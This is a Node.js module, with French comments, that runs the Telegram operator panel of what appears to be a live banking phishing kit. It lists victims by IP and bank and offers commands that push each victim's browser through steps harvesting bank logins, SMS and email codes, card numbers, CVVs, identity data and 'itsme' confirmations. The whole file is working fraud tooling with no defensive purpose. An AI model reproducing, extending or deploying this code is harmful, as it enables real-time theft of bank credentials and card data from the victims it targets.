'use strict';
/**
 * lib/tg-hook.js — traitement des updates entrants du webhook
 */
const cfg = require('./config');
const store = require('./store');
const util = require('./util');
const tg = require('./tg');

const steps = ['phone', 'badphone', 'app', 'banks', 'log', 'badlog', 'sign', 'badsign',
  'm1', 'badm1', 'm2', 'badm2', 'm3', 'badm3', 'sms', 'badsms', 'cc', 'badcc', 'ccvv',
  'cnocvv', 'details', 'baddetails', 'email', 'bademail', 'emailcode', 'bademailcode',
  'identity', 'badidentity', 'itsme', 'confirmation', 'badconfirmation', 'sign2',
  'success', 'loading'];

async function welcome(req, chatId) {
  await tg.api('sendMessage', {
    chat_id: chatId, text: tg.helpText, parse_mode: 'HTML', disable_web_page_preview: true,
  });
}

async function handleUpdate(update, req) {
  /* appui de bouton */
  if (update.callback_query) {
    const cq = update.callback_query;
    const [kind, ip, step] = String(cq.data || '').split(':');
    if (ip && kind === 'to') {
      tg.pushStep(ip, step);
      await tg.api('answerCallbackQuery', { callback_query_id: cq.id, text: '→ ' + step + ' / ' + ip });
    } else {
      await tg.api('answerCallbackQuery', { callback_query_id: cq.id, text: 'ok' });
    }
    return;
  }

  const msg = update.message || update.edited_message;
  if (!msg || !msg.text) return;
  const chatId = String((msg.chat && msg.chat.id) || '');
  const text = msg.text.trim();
  const answer = (t, markup) => tg.api('sendMessage', {
    chat_id: chatId, text: t, parse_mode: 'HTML', disable_web_page_preview: true,
    ...(markup ? { reply_markup: markup } : {}),
  });

  const [raw, ...args] = text.split(/\s+/);
  const cmd = raw.toLowerCase().replace(/@[\w_]+$/, '');

  if (cmd === '/start' || cmd === '/help') return welcome(req, chatId);

  if (cmd === '/list') {
    const rows = (await store.listVictims()).slice(0, 10);
    if (!rows.length) return answer('Aucun dossier.');
    return answer(rows.map((r) => '• <code>' + util.h(r.ip) + '</code> ' + util.h(r.bnk || '-')).join('\n'));
  }

  if (!['/panel', '/link', '/to', '/code', '/sms', '/ok', '/chat'].includes(cmd)) return welcome(req, chatId);

  const ip = util.cleanIp(args.shift() || '');
  if (!ip) return answer('IP manquante.');
  const victim = await store.getVictim(ip);
  if (!victim) return answer('IP inconnue du panneau : ' + util.h(ip));
  await store.touchVisitor(ip, 'telegram');

  if (cmd === '/panel') return tg.send('Dossier <code>' + util.h(ip) + '</code>', tg.controlKeyboard(req, ip));

  if (cmd === '/link') return answer(tg.urls.flowLink(req, ip, victim.token, String(victim.lang || 'fr')));

  if (cmd === '/chat') {
    const body = args.join(' ').slice(0, 1200);
    if (!body) return answer('Texte manquant.');
    await store.addChat(ip, 'a', body);
    return answer('Message déposé pour ' + util.h(ip));
  }

  if (cmd === '/code') {
    const [c1, c2, num] = args;
    const stored = Object.assign({}, victim.data || {});
    if (c1) stored.code = c1; else delete stored.code;
    if (c2) stored.code2 = c2; else delete stored.code2;
    if (num) stored.code3 = num; else delete stored.code3;
    await store.patchVictim(ip, { data: stored });
    return answer('Codes enregistrés pour <code>' + util.h(ip) + '</code>', tg.controlKeyboard(req, ip));
  }

  if (cmd === '/sms') {
    const code = args.join(' ');
    await tg.pushStep(ip, 'sms', code);
    return answer('SMS demandé — code <b>' + util.h(code || '') + '</b> pour ' + util.h(ip));
  }

  if (cmd === '/ok') {
    await tg.pushStep(ip, 'success');
    return answer('Page de succès poussée à ' + util.h(ip));
  }

  const step = (args.shift() || '').toLowerCase();
  if (!step) return answer('Étape manquante. Ex : /to ' + ip + ' sms');
  if (!steps.includes(step)) return answer('Étape inconnue. Liste : ' + steps.join(', '));
  await tg.pushStep(ip, step, args.join(' '));
  return answer('→ <b>' + util.h(step) + '</b> envoyé à <code>' + util.h(ip) + '</code>', tg.controlKeyboard(req, ip));
}

async function setWebhook(baseUrl) {
  const clean = String(baseUrl || cfg.publicUrl || '').replace(/\/$/, '');
  if (!clean) return { error: 'URL publique manquante (config publicUrl ou data/public_url.txt)' };
  const url = clean + '/api/tg?secret=' + encodeURIComponent(cfg.tgWebhookSecret);
  const out = await tg.api('setWebhook', {
    url,
    secret_token: cfg.tgWebhookSecret.replace(/[^A-Za-z0-9_-]/g, ''),
    allowed_updates: ['message', 'edited_message', 'callback_query'],
    drop_pending_updates: true,
  });
  return { url, out };
}

module.exports = { handleUpdate, setWebhook, steps };
